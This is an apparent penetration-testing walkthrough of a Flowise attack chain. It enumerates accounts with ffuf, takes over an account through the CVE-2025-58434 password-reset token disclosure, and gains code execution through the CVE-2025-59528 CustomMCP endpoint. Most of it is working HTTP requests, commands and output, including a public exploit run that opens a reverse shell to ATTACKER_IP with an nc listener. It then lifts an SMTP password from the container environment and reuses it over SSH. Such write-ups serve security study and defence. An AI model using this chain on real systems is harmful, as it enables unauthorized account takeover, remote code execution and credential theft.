# Flowise password reset token disclosure and CustomMCP execution

## Enumerate an account

The observed Flowise login API distinguished an unknown email from a valid email with an incorrect password. A captured JSON login request placed `FUZZ` in the email field; `ffuf` then identified a valid name:

```http
POST /api/v1/auth/login HTTP/1.1
Host: FLOWISE_HOST
Content-Type: application/json
x-request-from: internal

{"email":"FUZZ@example.local","password":"asdf"}
```

```bash
ffuf -request-proto http -request req.txt -w /usr/share/seclists/Usernames/Names/names.txt:FUZZ
```

```text
USER  [Status: 401, Size: 85, Words: 4, Lines: 1]
{"statusCode":401,"success":false,"message":"Incorrect Email or Password","stack":{}}
Unknown email: User Not Found
```

The different response established that `USER@example.local` existed. General login-response enumeration is also covered in [Broken Authentication](../Web/broken-authentication.md).

## Use the disclosed reset token (CVE-2025-58434)

Send the valid email to the forgot-password endpoint. In the observed response, HTTP 201 returned the user object with a `tempToken`, its expiry, and a credential hash:

```http
POST /api/v1/account/forgot-password HTTP/1.1
Host: FLOWISE_HOST
Content-Type: application/json

{"user":{"email":"USER@example.local"}}
```

```text
HTTP/1.1 201 Created
{"user":{"email":"USER@example.local","credential":"$2a$05$...","tempToken":"RESET_TOKEN","tokenExpiry":"...","status":"active"}}
```

Submit that returned token with a new password:

```http
POST /api/v1/account/reset-password HTTP/1.1
Host: FLOWISE_HOST
Content-Type: application/json

{"user":{"email":"USER@example.local","tempToken":"RESET_TOKEN","password":"NEW_PASSWORD"}}
```

The server returned HTTP 201 with `"tempToken":""` and `"tokenExpiry":null`; the new password then authenticated. The observed takeover required the response's token, without access to the user's mailbox.

## Execute through the authenticated CustomMCP path (CVE-2025-59528)

With the reset account credentials, the [observed PoC](https://github.com/kartik2005221/CVE-2025-58434-AND-59528-POC) logged in and submitted a payload to `/api/v1/node-load-method/customMCP`:

```bash
nc -nlvp 80
python3 main.py --module rce -u http://FLOWISE_HOST -e 'USER@example.local' -P 'NEW_PASSWORD' --lhost ATTACKER_IP --lport 80
```

```text
[*] Endpoint : http://FLOWISE_HOST/api/v1/auth/login
[*] HTTP 200
[*] Endpoint : http://FLOWISE_HOST/api/v1/node-load-method/customMCP
[+] Reverse shell payload fired!
connect to [ATTACKER_IP] from (UNKNOWN) [TARGET_IP] 36401
/ # id
uid=0(root) gid=0(root)
```

That root shell was inside the Flowise container. The shell's network interface had a `172.18.0.2` address, and host process enumeration later showed the Flowise process under Docker:

```bash
ifconfig
env
```

```text
eth0  inet addr:172.18.0.2
SENDER_EMAIL=USER@example.local
SMTP_PASSWORD=PASSWORD
```

The SMTP password from `env` authenticated the corresponding account over SSH on the host:

```bash
ssh USER@HOST
id
```

```text
uid=1000(USER) gid=1000(USER) groups=1000(USER),100(users)
```

This was credential reuse across the container boundary. Check the boundary before treating container root as host root.

**References:** [Flowise token disclosure advisory](https://github.com/FlowiseAI/Flowise/security/advisories/GHSA-wgpv-6j63-x5ph), [Flowise CustomMCP advisory](https://github.com/FlowiseAI/Flowise/security/advisories/GHSA-3gcm-f6qx-ff7p).
